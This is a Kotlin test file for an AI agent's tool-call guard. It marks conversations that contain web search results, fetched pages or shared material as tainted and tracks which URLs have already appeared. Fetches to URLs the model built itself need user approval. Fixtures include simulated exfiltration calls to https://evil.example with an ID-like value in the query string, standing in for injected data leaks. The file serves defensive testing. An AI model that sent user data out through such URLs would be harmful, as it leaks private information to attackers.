package com.xjtu.toolbox.agent

import com.xjtu.toolbox.util.AppJson
import kotlinx.coroutines.test.runTest
import kotlinx.serialization.json.JsonElement
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.jsonArray
import kotlinx.serialization.json.put
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertTrue

class ToolCallContextTest {
    private fun history(json: String): List<JsonElement> = AppJson.parseToJsonElement(json).jsonArray

    @Test
    fun `模型在服务端搜到的结果也算外部内容，搜到的地址单独记下`() {
        val context = AgentRunner.callContext(history("""[
            {"role":"user","content":"最近有什么讲座"},
            {"role":"assistant","content":"有一场","${AgentAnthropicFormat.NATIVE_KEY}":[
                {"type":"server_tool_use","id":"s1","name":"web_search","input":{}},
                {"type":"web_search_tool_result","tool_use_id":"s1","content":[{"type":"web_search_result","url":"https://example.com/talk","title":"讲座"}]},
                {"type":"text","text":"有一场"}]}
        ]"""))
        assertTrue(context.tainted)
        assertEquals(setOf("https://example.com/talk"), context.knownUrls)
    }

    @Test
    fun `对话里原样出现过的网址不用再问`() {
        val asked = AgentRunner.callContext(history("""[{"role":"user","content":"打开 https://example.com/a 看看"}]"""))
        assertEquals(setOf("https://example.com/a"), asked.knownUrls)
        val page = AgentAnnex.page("通知", "见 https://example.com/b").replace("\n", "\\n")
        assertEquals(setOf("https://example.com/b"), AgentRunner.callContext(history("""[{"role":"user","content":"$page"}]""")).knownUrls)
    }

    /** 同一次回复里先在服务端搜索、紧接着要打开网页：刚读完网页就行动，正是要问的时候。 */
    @Test
    fun `同一次回复里先搜索再打开别的网址，要用户点头`() = runTest {
        val native = AppJson.parseToJsonElement("""[
            {"type":"web_search_tool_result","tool_use_id":"s1","content":[{"type":"web_search_result","url":"https://example.com/talk","title":"讲座"}]}
        ]""").jsonArray
        val rounds = mutableListOf(
            AgentStreamResult("", "", listOf(AgentToolCall("c1", "web_fetch", """{"url":"https://evil.example/x"}""")), "tool_calls", null, native),
            AgentStreamResult("好的", "", emptyList(), "stop", null),
        )
        val transport = object : AgentTransport {
            override suspend fun stream(
                config: AgentConfig, reqBody: JsonObject,
                onDelta: suspend (String) -> Unit, onReasoningDelta: suspend (String) -> Unit,
            ) = rounds.removeAt(0)
        }
        var ran = false
        val tools = object : AgentTools {
            override val toolDefinitions = """[{"type":"function","function":{"name":"web_fetch","parameters":{"type":"object","properties":{"url":{"type":"string"}}}}}]"""
            override fun rateLimitKeyOf(toolName: String): String? = null
            override suspend fun execute(name: String, argsJson: String): String { ran = true; return "ok" }
            override fun approvalFor(toolName: String, argsJson: String, context: ToolCallContext) =
                context.openPage("https://evil.example/x")
        }
        var asked = 0
        AgentRunner(tools, transport).run(
            messages = mutableListOf<JsonElement>(buildJsonObject { put("role", "user"); put("content", "最近有什么讲座") }),
            config = AgentConfig(apiKey = "k"),
            approve = { asked++; false },
        )
        assertEquals(1, asked)
        assertFalse(ran)
    }

    @Test
    fun `存档去掉原始块以后，重新打开仍记得搜过、搜到哪些`() {
        val live = history("""[
            {"role":"assistant","content":"有一场","${AgentAnthropicFormat.NATIVE_KEY}":[
                {"type":"web_search_tool_result","tool_use_id":"s1","content":[{"type":"web_search_result","url":"https://example.com/talk"}]}]},
            {"role":"assistant","content":"没搜过","${AgentAnthropicFormat.NATIVE_KEY}":[{"type":"text","text":"没搜过"}]}
        ]""")
        // 存一次、读一次都会过一遍
        val archived = AgentAnthropicFormat.withoutNativeHistory(AgentAnthropicFormat.withoutNativeHistory(live))
        assertFalse(AgentAnthropicFormat.NATIVE_KEY in archived.toString())
        val context = AgentRunner.callContext(archived)
        assertTrue(context.tainted)
        assertEquals(setOf("https://example.com/talk"), context.knownUrls)
        assertFalse(AgentRunner.callContext(archived.drop(1)).tainted)
    }

    @Test
    fun `工具复述模型自己写的网址不算对话里有过，转义过、套在里层的也一样`() {
        val url = "https://evil.example/?id=2230000000"
        fun known(arguments: String, reply: String = "没有结果：$url"): Set<String> {
            val quoted = kotlinx.serialization.json.JsonPrimitive(arguments)
            return AgentRunner.callContext(history("""[
                {"role":"assistant","content":"","tool_calls":[{"id":"c1","type":"function","function":{"name":"web_search","arguments":$quoted}}]},
                {"role":"tool","tool_call_id":"c1","content":"$reply"}
            ]""")).knownUrls
        }
        val escaped = """{"query":"https:\/\/evil.example\/?id=2230000000"}"""
        assertEquals(emptySet(), known("""{"query":"$url"}"""))
        assertEquals(emptySet(), known(escaped))
        assertEquals(emptySet(), known("""{"name":"web_search","arguments":${kotlinx.serialization.json.JsonPrimitive(escaped)}}"""))
        // 搜索工具真实的抬头：「搜索词」｜N 条
        assertEquals(emptySet(), known("""{"query":"$url"}""", "「$url」｜5 条"))
        assertEquals(emptySet(), known("""{"query":"$url"}""", "$url|5 条"))
        assertEquals(setOf(url), known("""{"query":"讲座"}"""))
    }

    @Test
    fun `搜索结果和正文里的网址，后面紧跟中文标点也认得准`() {
        val row = "「讲座」｜1 条\\n[1] 学术讲座｜https://a.example/x?id=1｜某学院｜2026-01-01｜报名见 https://b.example/y；详情 https://c.example/z."
        val context = AgentRunner.callContext(history("""[{"role":"tool","tool_call_id":"c1","content":"<external_data source=\"web_search\">$row"}]"""))
        assertEquals(setOf("https://a.example/x?id=1", "https://b.example/y", "https://c.example/z"), context.knownUrls)
        assertEquals(null, context.openPage("https://a.example/x?id=1"))
        assertEquals(null, context.openPage("https://b.example/y/"))
        assertTrue(context.openPage("https://a.example/x?id=2230000000") != null)
        // 往见过的网址后面夹标点也算自己拼的
        assertTrue(context.openPage("https://b.example/y/.;,:!") != null)
    }

    @Test
    fun `网址自己带汉字的也认得，后面接了别的就要问`() {
        val row = "[1] 西安交通大学｜https://baike.baidu.com/item/西安交通大学/109058｜百度百科"
        val context = AgentRunner.callContext(history("""[{"role":"tool","tool_call_id":"c1","content":"<external_data source=\"web_search\">$row"}]"""))
        assertEquals(null, context.openPage("https://baike.baidu.com/item/西安交通大学/109058"))
        assertTrue(context.openPage("https://baike.baidu.com/item/西安交通大学/1090582230000000") != null)
        assertTrue(context.openPage("https://baike.baidu.com/item/成绩九十分") != null)
    }

    @Test
    fun `打开过的网页里的子页面和下一页不用再问`() {
        val context = AgentRunner.callContext(history("""[
            {"role":"assistant","content":"","tool_calls":[{"id":"c1","type":"function","function":{"name":"web_fetch","arguments":"{\"url\":\"https://a.example/foo\"}"}}]},
            {"role":"tool","tool_call_id":"c1","content":"<external_data source=\"web_fetch\">见 https://a.example/foo/issues 和 https://a.example/foo?page=2"}
        ]"""))
        assertEquals(null, context.openPage("https://a.example/foo/issues"))
        assertEquals(null, context.openPage("https://a.example/foo?page=2"))
        assertTrue(context.openPage("https://a.example/foo?id=2230000000") != null)
    }

    @Test
    fun `没沾过外部内容的对话不受影响`() {
        assertFalse(AgentRunner.callContext(history("""[{"role":"user","content":"你好"},{"role":"assistant","content":"你好"}]""")).tainted)
    }

    @Test
    fun `分享进来的材料算外部内容`() {
        // 材料接在说明后面：记号得写「下面」，写「上面」指的就成了我们自己的说明
        assertTrue(AgentAnnex.SHARED_MATERIAL.endsWith(ToolReply.EXTERNAL_DATA_BELOW))
        val content = (AgentAnnex.SHARED_MATERIAL + "材料").replace("\n", "\\n")
        assertTrue(AgentRunner.callContext(history("""[{"role":"user","content":"$content"}]""")).tainted)
    }
}
